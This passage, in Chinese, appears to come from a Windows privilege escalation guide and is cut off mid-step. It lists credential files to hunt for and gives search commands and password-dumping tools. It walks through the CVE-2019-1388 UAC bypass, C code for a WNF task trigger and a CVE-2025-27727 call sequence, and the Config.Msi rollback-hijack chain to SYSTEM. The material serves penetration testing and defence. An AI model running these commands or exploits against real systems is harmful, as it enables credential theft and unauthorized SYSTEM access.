SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

Password Safe v3 数据库通常使用 `.psafe3` 扩展名。将匹配的文件名视为可能的加密保险库线索；文件存在并不能证明你能读取或解锁它，也不能证明你能使用其中存储的凭据。检查可访问的用户配置文件和已配置的文件共享根目录，了解此类文件的存储位置。

可读取的 KeePass `.kdbx` 文件同样只能作为加密保险库的线索。要解锁它，需要实际的主密码，以及任何已配置的密钥文件或账户验证因素。如果授权审查在某条目中发现 LM:NT 哈希对，在考虑使用 [哈希传递](../ntlm/README.md#pass-the-hash)之前，应先验证所指账户，并确认 NT 哈希仍然有效且目标的 NTLM 服务接受该哈希。保险库条目本身不会授予 Administrator 或 SYSTEM 权限；还必须具备远程服务访问权限、账户权限，并完成任何单独的服务执行步骤。清单报告应记录保险库路径及其可读性，而不是输出数据库或其中存储的凭据。

搜索所有建议的文件：

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == *.psafe3 == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

#### <span class="translation-source-anchor" id="search-command-variant-without-the-password-safe-extension"></span>不含 Password Safe 扩展名的搜索命令变体

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

```
Get-Childitem –Path C:\ -Include *unattend*,*sysprep* -File -Recurse -ErrorAction SilentlyContinue | where {($_.Name -like "*.xml" -or $_.Name -like "*.txt" -or $_.Name -like "*.ini")}
```

### <span class="translation-source-anchor" id="credentials-in-the-recyclebin"></span>回收站中的凭据

还应检查回收站，查找其中是否有凭据

检查可访问的回收站条目，查找已删除的备份和配置档案，以及文件名明确提及凭据的文件。有用的 `.7z`、`.zip` 或 `.rar` 备份可能已有数月之久，且文件名看起来很普通。Windows 会在 `$I` 记录中存储原始路径和删除时间，并将已删除文件保存为与之配对的 `$R` 条目；打开档案前，应检查元数据以及当前身份是否具有读取权限。可见内容取决于卷、用户 SID 和文件权限，因此列表为空并不能证明不存在可恢复的备份。将档案名称视为待审查线索，而不是其中含有有效机密的证明。

可访问的已删除 `.pfx` 文件也可能是**代码签名**线索。如果其中包含可访问的私钥，该密钥便可用于签署被修改的 PowerShell 脚本；[PowerShell 要求使用带有私钥的代码签名证书](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/set-authenticodesignature)， 并且[AppLocker 发布者规则会评估签署者的身份和规则范围](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/understanding-the-publisher-rule-condition-in-applocker)。跨账户执行需要当前身份能够修改指定脚本、有效规则接受该脚本面向目标账户生成的签名，并且确有计划任务或其他更高权限的使用方运行该脚本。仅凭 `.pfx` 文件名、证书主题或可写脚本，无法证明这条链路成立。在打开私钥材料或触发任务之前，请检查元数据、ACL、策略和计划命令。

还应检查可访问的消息客户端配置文件数据库、备注和收到的文件，以寻找凭据线索。BitLocker 恢复密钥导出文件可能以 HTML 或 TXT 格式存储，有时也会放在带名称的备份存档中。此类材料可能用于访问另一个加密数据卷，其中包含较早的备份；仅在获得授权时检查该卷和存档。如果备份中包含 `NTDS.dit`，则离线恢复域凭据还需要匹配的 `SYSTEM` 配置单元，详情请参阅[备份与特权组工作流](../active-directory-methodology/privileged-groups-and-token-privileges.md)。仅凭文件名和锁定的卷，无法证明其中存在可用的恢复密钥或域备份。

要**恢复**多个程序保存的密码，可以使用：[http://www.nirsoft.net/password_recovery_tools.html](http://www.nirsoft.net/password_recovery_tools.html)

### <span class="translation-source-anchor" id="inside-the-registry"></span>注册表中的内容

**其他可能包含凭据的注册表项**

```bash
reg query "HKCU\Software\ORL\WinVNC3\Password"
reg query "HKLM\SYSTEM\CurrentControlSet\Services\SNMP" /s
reg query "HKCU\Software\TightVNC\Server"
reg query "HKCU\Software\OpenSSH\Agent\Key"
```

[**从注册表中提取 OpenSSH 密钥。**](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)

### <span class="translation-source-anchor" id="browsers-history"></span>浏览器历史记录

应检查存储 **Chrome 或 Firefox** 密码的数据库。\
应检查存储 **Chrome、Edge 或 Firefox** 密码的数据库。\
还应检查浏览器历史记录、书签和收藏夹，其中可能保存了某些**密码**。

对于当前用户常规的 Edge **Default** 配置文件，`Login Data` 位于 `%LOCALAPPDATA%\Microsoft\Edge\User Data\Default` 下，而 `Local State` 位于其上级 `User Data` 目录中。[Microsoft 说明了默认配置文件的位置](https://learn.microsoft.com/en-us/deployedge/edge-learnmore-create-user-directory-vars)；其他配置文件或 `UserDataDir` 策略可能会改变此位置。文件存在只能作为凭据存储位置的线索：请确认文件可读、适用用户的 DPAPI 上下文或其他获授权的密钥材料可用，并确认已保存的登录信息是否属于权限更高的账户。仅枚举路径时，无需打开数据库或打印解密后的密码。

对于 Firefox，[Mozilla 文档说明](https://support.mozilla.org/en-US/kb/recovering-important-data-from-an-old-profile)，配置文件中的 `key4.db` 和 `logins.json` 分别是配对的密钥文件和加密登录信息文件。它们的存在只能作为线索：请检查两个文件是否都可读、是否存在已保存的条目，以及密钥是否受主密码保护，然后再判断凭据是否可用。如果找回的凭据属于域账户，请分别检查该账户实际拥有的组控制权限，以及该组的[LAPS 密码读取或解密权限](../active-directory-methodology/laps.md)；仅凭浏览器痕迹无法证明存在通往管理员权限的路径。

从浏览器中提取密码的工具：

- Mimikatz：`dpapi::chrome`
- [**SharpWeb**](https://github.com/djhohnstein/SharpWeb)
- [**SharpChromium**](https://github.com/djhohnstein/SharpChromium)
- [**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI)

### <span class="translation-source-anchor" id="com-dll-overwriting"></span>**COM DLL 覆盖**

**组件对象模型 (COM)** 是 Windows 操作系统内置的一项技术，允许不同语言的软件组件之间进行**相互通信**》。每个 COM 组件都通过类 ID (CLSID) **进行标识**，并且每个组件通过一个或多个接口提供功能，这些接口通过接口 ID (IID) 进行标识。

COM 类和接口分别在注册表中的 **HKEY\CLASSES\ROOT\CLSID** 和 **HKEY\CLASSES\ROOT\Interface** 下定义。此注册表由 **HKEY\LOCAL\MACHINE\Software\Classes** + **HKEY\CURRENT\USER\Software\Classes** = **HKEY\CLASSES\ROOT。** 合并创建。

在此注册表的 CLSID 中，可以找到子注册表 **InProcServer32**，其中包含一个指向 **DLL** 的**默认值**，以及一个名为 **ThreadingModel** 的值，其值可以是 **Apartment**（单线程）， **Free**（多线程）、**Both**（单线程或多线程）或 **Neutral**（线程中立）。

![浏览器历史记录 - COM DLL 覆盖：在此注册表的 CLSID 中，可以找到子注册表 InProcServer32，其中包含一个指向 DLL 的默认值，以及一个值……](<../../images/image (729).png>)

基本上，如果你可以**覆盖任何将要执行的 DLL**，而该 DLL 将由其他用户执行，那么你就可以**提升权限**。

要了解攻击者如何将 COM 劫持用作持久化机制，请查看：


{{#ref}}
com-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="generic-password-search-in-files-and-registry"></span>**在文件和注册表中搜索通用密码**

**搜索文件内容**

```bash
cd C:\ & findstr /SI /M "password" *.xml *.ini *.txt
findstr /si password *.xml *.ini *.txt *.config
findstr /spin "password" *.*
```

**按特定文件名搜索文件**

```bash
dir /S /B *pass*.txt == *pass*.xml == *pass*.ini == *cred* == *vnc* == *.config*
where /R C:\ user.txt
where /R C:\ *.ini
```

**在注册表中搜索键名和密码**

```bash
REG QUERY HKLM /F "password" /t REG_SZ /S /K
REG QUERY HKCU /F "password" /t REG_SZ /S /K
REG QUERY HKLM /F "password" /t REG_SZ /S /d
REG QUERY HKCU /F "password" /t REG_SZ /S /d
```

### <span class="translation-source-anchor" id="tools-that-search-for-passwords"></span>密码搜索工具

[**MSF-Credentials Plugin**](https://github.com/carlospolop/MSF-Credentials) **是一个 msf** 插件，我创建此插件是为了在受害者系统中**自动执行每个用于搜索凭据的 Metasploit POST 模块**。\
[**Winpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) 会自动搜索此页面提到的所有包含密码的文件。\
[**Lazagne**](https://github.com/AlessandroZ/LaZagne) 是另一个从系统中提取密码的优秀工具。

[**SessionGopher**](https://github.com/Arvanaghi/SessionGopher) 工具会搜索多个以明文保存这些数据的工具中的**会话**、**用户名**和**密码**（PuTTY、WinSCP、FileZilla、SuperPuTTY 和 RDP）。

```bash
Import-Module path\to\SessionGopher.ps1;
Invoke-SessionGopher -Thorough
Invoke-SessionGopher -AllDomain -o
Invoke-SessionGopher -AllDomain -u domain.com\adm-arvanaghi -p s3cr3tP@ss
```

## <span class="translation-source-anchor" id="leaked-handlers"></span>泄露的处理程序

想象一下，**一个以 SYSTEM 身份运行的进程使用 `OpenProcess()` 打开一个新进程**，并拥有**完全访问权限**。同一进程**还会创建一个新进程**（`CreateProcess()`），该进程**权限较低，但会继承主进程的所有打开句柄**。\
接下来，如果你对**这个低权限进程拥有完全访问权限**，就可以获取由 `OpenProcess()` 创建的、指向特权进程的**打开句柄**，并**注入 shellcode**。\
[阅读此示例，详细了解**如何检测并利用此漏洞**。](leaked-handle-exploitation.md)\
[阅读这篇**其他文章，更全面地了解如何测试和滥用进程及线程继承的其他打开句柄（具有不同权限级别，不限于完全访问权限）**](http://dronesec.pw/blog/2019/08/22/exploiting-leaked-process-and-thread-handles/)。

## <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>命名管道客户端模拟

共享内存段也称为**管道**，可用于进程间通信和数据传输。

Windows 提供了一项名为**命名管道**的功能，使无关进程能够共享数据，甚至可以跨网络共享。这类似于客户端/服务器架构，角色分别称为**命名管道服务器**和**命名管道客户端**。

当**客户端**通过管道发送数据时，创建该管道的**服务器**可以在拥有必要的 **SeImpersonate** 权限的前提下，**冒充** **客户端**的身份。如果能找到一个通过管道通信、且你可以模拟其通信的**特权进程**，那么当该进程与您建立的管道交互时，你就有机会通过冒充其身份来**提升权限**。有关如何执行此类攻击的说明，请参阅[**此处**](named-pipe-client-impersonation.md)和[**此处**](#from-high-integrity-to-system)的实用指南。

另外，以下工具可以让你使用 Burp 之类的工具**拦截命名管道通信：** [**https://github.com/gabriel-sztejnworcel/pipe-intercept**](https://github.com/gabriel-sztejnworcel/pipe-intercept) **以及 此工具可以列出并查看所有管道，以查找提权路径** [**https://github.com/cyberark/PipeViewer**](https://github.com/cyberark/PipeViewer)

## <span class="translation-source-anchor" id="telephony-tapsrv-remote-dword-write-to-rce"></span>Telephony tapsrv 远程 DWORD 写入进而实现 RCE

服务器模式下的 Telephony 服务（TapiSrv）会公开 `\\pipe\\tapsrv`（MS-TRP）。远程经过身份验证的客户端可以滥用基于 mailslot 的异步事件路径，将 `ClientAttach` 转变为对任何现有文件执行任意**4 字节写入**；该文件必须可由 `NETWORK SERVICE` 写入。随后即可获得 Telephony 管理员权限，并以服务身份加载任意 DLL。完整流程如下：

- 将 `pszDomainUser` 设置为一个可写的现有路径，并调用 `ClientAttach` → 服务通过 `CreateFileW(..., OPEN_EXISTING)` 打开该路径，并将其用于异步事件写入。
- 每个事件都会将攻击者控制的 `InitContext`（来自 `Initialize`）写入该句柄。使用 `LRegisterRequestRecipient`（`Req_Func 61`）注册线路应用，触发 `TRequestMakeCall`（`Req_Func 121`），然后通过 `GetAsyncEvents`（`Req_Func 0`）获取事件，最后注销并关闭，以重复执行可确定的写入。
- 将自己添加到 `C:\Windows\TAPI\tsec.ini` 中的 `[TapiAdministrators]`，重新连接，然后使用任意 DLL 路径调用 `GetUIDllName`，以 `NETWORK SERVICE` 身份执行 `TSPI_providerUIIdentify`。

更多详情：

{{#ref}}
telephony-tapsrv-arbitrary-dword-write-to-rce.md
{{#endref}}

## <span class="translation-source-anchor" id="misc"></span>其他

### <span class="translation-source-anchor" id="file-extensions-that-could-execute-stuff-in-windows"></span>可在 Windows 中执行内容的文件扩展名

查看此页面：**[https://filesec.io/](https://filesec.io/)**

### <span class="translation-source-anchor" id="protocol-handler--shellexecute-abuse-via-markdown-renderers"></span>通过 Markdown 渲染器滥用协议处理程序 / ShellExecute

传递给 `ShellExecuteExW` 的可点击 Markdown 链接可能触发危险的 URI 处理程序（`file:`、`ms-appinstaller:` 或任何已注册的方案），并以当前用户身份执行攻击者控制的文件。参见：

{{#ref}}
../protocol-handler-shell-execute-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="monitoring-command-lines-for-passwords"></span>**监控命令行中的密码**

获取用户 shell 后，可能会有计划任务或其他进程正在执行，并且它们会**在命令行中传递凭据**。下面的脚本每两秒捕获一次进程命令行，并将当前状态与上一个状态进行比较，输出任何差异。

```bash
while($true)
{
  $process = Get-WmiObject Win32_Process | Select-Object CommandLine
  Start-Sleep 1
  $process2 = Get-WmiObject Win32_Process | Select-Object CommandLine
  Compare-Object -ReferenceObject $process -DifferenceObject $process2
}
```

## <span class="translation-source-anchor" id="stealing-passwords-from-processes"></span>从进程中窃取密码

## <span class="translation-source-anchor" id="from-low-priv-user-to-ntauthority-system-cve-2019-1388--uac-bypass"></span>从低权限用户提升至 NT\AUTHORITY SYSTEM（CVE-2019-1388）/ UAC 绕过

如果你能够访问图形界面（通过控制台或 RDP）且已启用 UAC，在某些版本的 Microsoft Windows 中，可以从非特权用户身份运行终端或任何其他进程，例如“NT\AUTHORITY SYSTEM”。

这使得利用同一个漏洞即可同时提升权限并绕过 UAC。此外，无需安装任何东西，而且在此过程中使用的二进制文件由 Microsoft 签名并发布。

受影响的系统包括：

```
SERVER
======

Windows 2008r2	7601	** link OPENED AS SYSTEM **
Windows 2012r2	9600	** link OPENED AS SYSTEM **
Windows 2016	14393	** link OPENED AS SYSTEM **
Windows 2019	17763	link NOT opened


WORKSTATION
===========

Windows 7 SP1	7601	** link OPENED AS SYSTEM **
Windows 8		9200	** link OPENED AS SYSTEM **
Windows 8.1		9600	** link OPENED AS SYSTEM **
Windows 10 1511	10240	** link OPENED AS SYSTEM **
Windows 10 1607	14393	** link OPENED AS SYSTEM **
Windows 10 1703	15063	link NOT opened
Windows 10 1709	16299	link NOT opened
```

要利用此漏洞，需要执行以下步骤：

```
1) Right click on the HHUPD.EXE file and run it as Administrator.

2) When the UAC prompt appears, select "Show more details".

3) Click "Show publisher certificate information".

4) If the system is vulnerable, when clicking on the "Issued by" URL link, the default web browser may appear.

5) Wait for the site to load completely and select "Save as" to bring up an explorer.exe window.

6) In the address path of the explorer window, enter cmd.exe, powershell.exe or any other interactive process.

7) You now will have an "NT\AUTHORITY SYSTEM" command prompt.

8) Remember to cancel setup and the UAC prompt to return to your desktop.
```

你可以在以下 GitHub 仓库中找到所有必需的文件和信息：

https://github.com/jas502n/CVE-2019-1388<sup>[[35]](#references)</sup>

## <span class="translation-source-anchor" id="from-administrator-medium-to-high-integrity-level--uac-bypass"></span>从管理员中等完整性级别提升至高完整性级别 / UAC 绕过

阅读此内容以**了解完整性级别**：


{{#ref}}
integrity-levels.md
{{#endref}}

然后**阅读此内容以了解 UAC 和 UAC 绕过**：


{{#ref}}
../authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="upload-directory-junctions-into-a-served-root"></span>将目录联接上传到提供服务的根目录

应用程序可能会创建一个路径可预测的上传子目录，将调用方提供的文件名写入该目录，然后处理该文件。如果低权限用户能在服务器端写入之前删除该子目录并将其替换为 NTFS 联接，那么写入操作可能会沿着联接进入由 Web 提供服务的目录。如果服务器会执行该文件类型，放置在此处的脚本便可在 Web 服务身份下运行。这是特定于应用程序的任意写入边界；仅有可写的上传目录或现存的联接并不能证明存在此问题。

检查上传处理程序中路径的具体构造方式和时序、用户对该子目录实际拥有的删除/创建权限、目标目录的有效 ACL、写入程序是否会跟随重解析点，以及 Web 服务器是否会执行目标目录中的文件。分别确认写入程序和 Web 服务器的进程身份。被动盘点可以显示目录 ACL 和重解析元数据，但无法确定处理程序的行为或未来是否会替换联接。如果执行进程使用服务帐户身份，请先检查**实际进程令牌**，再考虑其他令牌权限利用路径。

## <span class="translation-source-anchor" id="wnf-triggered-privileged-scheduled-task-cleanup"></span>由 WNF 触发的特权计划任务清理

即使计划任务拒绝手动执行，仍可能暴露一个非特权用户可触发的入口。审计特权任务时，导出其 XML，并检查**所有**触发器以及任务 DACL、主体和操作。特别是，`WnfStateChangeTrigger`会指定一个 Windows 通知设施（WNF）状态；如果当前用户有权向这个可保护状态发布更新， 即使设置了`<AllowStartOnDemand>false</AllowStartOnDemand>`，<sup>[[43]](#references)</sup>用户也能以任务配置的身份间接启动任务。

例如，Recall 的 `\Microsoft\Windows\WindowsAI\Recall\PolicyConfiguration` 任务以 SYSTEM 身份运行，接受标准用户对 WNF 状态 `7508BCA32C079E41` 的更新，随后检查 `%LOCALAPPDATA%\CoreAIPlatform.00\UKP\{GUID}`，即使 Recall 已禁用也是如此。<sup>[[43]](#references)</sup>

```powershell
schtasks /query /tn "<TASK>" /xml > task.xml
Select-String -Path .\task.xml -Pattern 'WnfStateChangeTrigger|StateName|UserId|ClassId|AllowStartOnDemand'
```

要测试是否可触发，请从 `ZwUpdateWnfStateData` 中解析 `ntdll.dll`，为这个八字节状态名称提交空更新，并将返回状态与任务的上次运行数据或 Procmon 活动相关联。以下精简探测程序使用 Recall 任务示例中的字节序列；请替换为被测任务导出的字节。<sup>[[43]](#references)</sup>

```c
#include <windows.h>
#include <winternl.h>
typedef NTSTATUS (WINAPI *UpdateWnf)(PVOID,PVOID,ULONG,PVOID,PVOID,PVOID,ULONG);
int main(void) {
    unsigned char stateName[8] = {0x75,0x08,0xBC,0xA3,0x2C,0x07,0x9e,0x41};
    HMODULE ntdll = LoadLibraryW(L"ntdll.dll");
    UpdateWnf update = (UpdateWnf)GetProcAddress(ntdll, "ZwUpdateWnfStateData");
    if (!update) return 1;
    return update(stateName, NULL, 0, NULL, NULL, NULL, 0) < 0;
}
```

### <span class="translation-source-anchor" id="turning-recursive-cleanup-into-privileged-deletion"></span>将递归清理变为特权删除

有用的原语不只是触发器本身，而是一个接受攻击者控制目录的特权清理例程。从枚举到最终修改追踪整个操作：配置文件/会话发现、通配符选出的子项、`SHCreateItemFromParsingName` 和 `IFileOperation::DeleteItem`，都是强烈迹象，表明先前检查过的路径名之后会被递归遍历。如果删除前没有相对于可信目录句柄打开并验证后代项，攻击者就能在枚举和使用之间改变路径解析结果。<sup>[[43]](#references)</sup>

将 WNF 触发器与下文所述的[oplock、联接点和对象管理器符号链接替换](#from-folder-contents-delete-to-system-eop)结合起来：oplock 会在清理程序选中合法子项后将其暂停， 同时替换可写的祖先目录，使恢复运行的特权删除操作通过`\RPC Control`解析到受保护目标。在 Recall 攻击链中，这导致 SYSTEM 删除 `C:\Config.Msi`，满足了文档所述 MSI 回滚技术的要求。<sup>[[31]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="nested-descendants-bypass-shallow-reparse-point-fixes"></span>嵌套后代项可绕过浅层重解析点修复

仅验证攻击者控制的根目录及其直接子项，并不能保障基于路径名的递归删除。保持这些已检查对象合法，并将联接点/oplock 替换操作移至它们下方的另一个子项中；`IFileOperation::DeleteItem` 最终会访问未经验证的后代项并跟随其新目标。CVE-2026-20941 正是由这类不完整修复造成的：首次 Recall 补丁验证了 `UKP` 和 GUID 格式的目录，却保留了原有的递归删除操作。<sup>[[43]](#references)</sup>

安全做法是相对于已信任的目录句柄打开**每个后代项**，获取并验证最终解析出的路径/对象，然后对经过验证的句柄应用删除处置。不要只验证路径前缀，随后又回到基于路径的递归删除。审查补丁时，还要检查实际调用点处的结构体：在这个案例中，对 `OBJECT_ATTRIBUTES` 处 `NtCreateFile` 的运行时检查显示，`RootDirectory` 非空，且名称 `{GUID}\\secure_file.lock` 是相对路径， 这证明反编译器输出具有误导性；它暗示还存在第二个 `FILE_DELETE_ON_CLOSE` 原语，实际并非如此。<sup>[[43]](#references)</sup>

## <span class="translation-source-anchor" id="from-arbitrary-folder-deletemoverename-to-system-eop"></span>从任意文件夹删除/移动/重命名到 SYSTEM 权限提升

相关技术详见[**这篇博客文章**](https://www.zerodayinitiative.com/blog/2022/3/16/abusing-arbitrary-file-deletes-to-escalate-privilege-and-other-great-tricks)，利用代码 [**可在此处获取**](https://github.com/thezdi/PoC/tree/main/FilesystemEoPs)。<sup>[[31]](#references)[[32]](#references)</sup>

该攻击基本上是利用 Windows Installer 的回滚功能，在卸载过程中用恶意文件替换合法文件。为此，攻击者需要创建一个**恶意 MSI 安装程序**，用来劫持 `C:\Config.Msi` 文件夹， Windows Installer 随后会使用该文件夹，在卸载其他 MSI 软件包时存储回滚文件；这些回滚文件经过篡改后会包含恶意载荷。

### <span class="translation-source-anchor" id="windows-installer-com-cleanup-path-injection-cve-2025-27727"></span>Windows Installer COM 清理路径注入（CVE-2025-27727）

低权限客户端可以通过 `CMsiConfigurationManager` COM 对象（CLSID/IID `{000C101C-0000-0000-C000-000000000046}`）访问以 SYSTEM 身份运行的 `msiexec.exe` 服务。逆向分析确定了相关的 `IMsiServer` 调用：位于 vtable 偏移 `0xA0` 处的 `MsiBeginTransactionW`、位于 `0xC8` 处的 `SetEEUIDirectoryAndFilter`，以及位于 `0x50` 处的 `CleanupTempPackages`。这些名称和偏移量是通过逆向分析得出的，在不同版本中可能有所变化。<sup>[[41]](#references)</sup>

对于非管理员用户，`SetEEUIDirectoryAndFilter` 仅在使用 `DELETE`、`FILE_FLAG_BACKUP_SEMANTICS` 和 `FILE_FLAG_OPEN_REPARSE_POINT` 打开所提供路径时模拟调用者身份。这证明调用者可以删除该目录，并且不会跟随重解析点，但它**并未**将经过检查的文件对象与后续清理操作绑定，也不能证明该文件对象是由 Windows Installer 创建的。<sup>[[41]](#references)</sup>

在调用 `MsiBeginTransactionW` 后，`SetEEUIDirectoryAndFilter` 会将该路径安排为文件夹，无论调用者传入的筛选参数为何。该服务会在 `HKLM\Software\Microsoft\Windows\CurrentVersion\Installer\TempPackages` 下写入一个命名的 `REG_DWORD` 值：值名称是由调用者控制的路径，数据 `0x00000002` 则是文件夹标志。随后，`CleanupTempPackages(NULL, FALSE)` 会直接进入清理流程。其提权后的工作线程会枚举注册表值，并将文件夹条目传递给递归执行的 `FDeleteFolder`，而不检查路径来源。如果常规删除失败，代码还会调用 `LockdownPath`、清除文件属性，然后重试。<sup>[[41]](#references)</sup>

从 `msi.dll` 中还原出的最简调用序列如下：<sup>[[41]](#references)</sup>

```c
CreateDirectoryW(L"C:\\Config.Msi", NULL);
HANDLE hDir = CreateFileW(L"C:\\Config.Msi",
    GENERIC_READ | WRITE_DAC | READ_CONTROL | DELETE,
    FILE_SHARE_READ, NULL, OPEN_EXISTING,
    FILE_FLAG_BACKUP_SEMANTICS, NULL);
CMsiConfigurationManager *server = CreateMsiServer();
server->MsiBeginTransactionW(L"PoC", 0, hWnd, &hTransaction);
server->SetEEUIDirectoryAndFilter(L"C:\\Config.Msi", 0);
server->CleanupTempPackages(NULL, FALSE);
```

有用的原语是路径复用，而不是通过联接点进行重定向。注册一个由攻击者创建的 `C:\Config.Msi`，将其移除，然后让 Windows Installer 稍后使用同一路径重新创建目录，并在其中存放受保护的回滚数据。清理操作信任过时的 `TempPackages` 名称，并以 SYSTEM 身份删除新目录。这绕过了 `FILE_FLAG_OPEN_REPARSE_POINT` 所要建立的边界和重定向信任缓解措施，因为此处不需要重解析点。<sup>[[41]](#references)</sup>

这种删除原语适用于下面的回滚链：保留独立的 `Installer\Folders` 记录，删除受保护的 `C:\Config.Msi`，以 NULL DACL 重新创建该目录，并在安装程序加固 DACL 之前保留一个授予 `WRITE_DAC` 权限的句柄。预先打开的句柄可通过 `NtSetSecurityObject` 恢复宽松的 DACL；之后，在回滚继续之前，可以替换生成的 `.rbs` 文件。<sup>[[41]](#references)</sup>

Microsoft 修复了此路径：启用新的功能门控后，阻止 `CMsiTransaction::SetEEUIDirectoryAndFilter` 调用 `ScheduleFileOrFolderDelete`。COM 调用仍可能返回成功，但它不再会将攻击者控制的路径放入 `TempPackages`。请安装 2025 年 4 月的 Windows 安全更新，不要以方法成功返回作为补丁测试。<sup>[[41]](#references)[[42]](#references)</sup>

概括而言，该技术如下：

1. **阶段 1 – 为劫持做准备（将 `C:\Config.Msi` 留空）**

- 步骤 1：安装 MSI
    - 创建一个 `.msi`，将一个无害文件（例如 `dummy.txt`）安装到可写文件夹（`TARGETDIR`）中。
    - 将安装程序标记为 **“UAC 兼容”**，这样**非管理员用户**就可以运行它。
    - 安装后，让一个指向该文件的**句柄**保持打开状态。

- 步骤 2：开始卸载
    - 卸载同一个 `.msi`。
    - 卸载过程开始将文件移至 `C:\Config.Msi`，并将其重命名为 `.rbf` 文件（回滚备份）。
    - 使用 `GetFinalPathNameByHandle`**轮询打开的文件句柄**，以检测文件何时变为 `C:\Config.Msi\<random>.rbf`。

- 步骤 3：自定义同步
    - `.msi` 包含一个**自定义卸载操作（`SyncOnRbfWritten`）**，该操作：
        - 在 `.rbf` 写入后发出信号。
        - 然后在另一个事件上**等待**，再继续卸载。

- 步骤 4：阻止删除 `.rbf`
    - 收到信号后，**打开 `.rbf` 文件**，但不使用 `FILE_SHARE_DELETE` ——这样**就能阻止文件被删除**。
    - 然后**发回信号**，以便完成卸载。
    - Windows Installer 无法删除 `.rbf`，而且由于无法删除所有内容，**`C:\Config.Msi` 不会被移除**。

- 步骤 5：手动删除 `.rbf`
    - 你（攻击者）手动删除 `.rbf` 文件。
    - 现在 **`C:\Config.Msi` 已为空**，可以进行劫持。

> 此时，**触发 SYSTEM 级任意文件夹删除漏洞**，以删除 `C:\Config.Msi`。

2. **阶段 2 – 用恶意脚本替换回滚脚本**

- 步骤 6：使用较弱的 ACL 重新创建 `C:\Config.Msi`
    - 自行重新创建 `C:\Config.Msi` 文件夹。
    - 设置**弱 DACL**（例如 Everyone:F），并使用`WRITE_DAC` **保持句柄处于打开状态**。

- 步骤 7：再次运行安装
    - 再次安装`.msi`，并设置：
        - `TARGETDIR`：可写位置。
        - `ERROROUT`：用于触发强制失败的变量。
    - 这次安装将再次用于触发**回滚**，此过程会读取`.rbs`和`.rbf`。

- 步骤 8：监控`.rbs`
    - 使用`ReadDirectoryChangesW`监控`C:\Config.Msi`，直到出现新的`.rbs`。
    - 记录其文件名。

- 步骤 9：回滚前同步
    - `.msi`包含一个**自定义安装操作（`SyncBeforeRollback`）**，该操作会：
        - 在创建`.rbs`时发出事件信号。
        - 然后**等待**后再继续。

- 步骤 10：重新应用弱 ACL
    - 收到`.rbs created`事件后：
        - Windows Installer 会向`C:\Config.Msi` **重新应用强 ACL**。
        - 但由于你仍持有具有`WRITE_DAC`权限的句柄，因此可以再次**重新应用弱 ACL**。

> ACL**只在打开句柄时强制执行**，因此你仍然可以写入该文件夹。

- 步骤 11：放入伪造的`.rbs`和`.rbf`
    - 用**伪造的回滚脚本**覆盖`.rbs`文件，指示 Windows 执行以下操作：
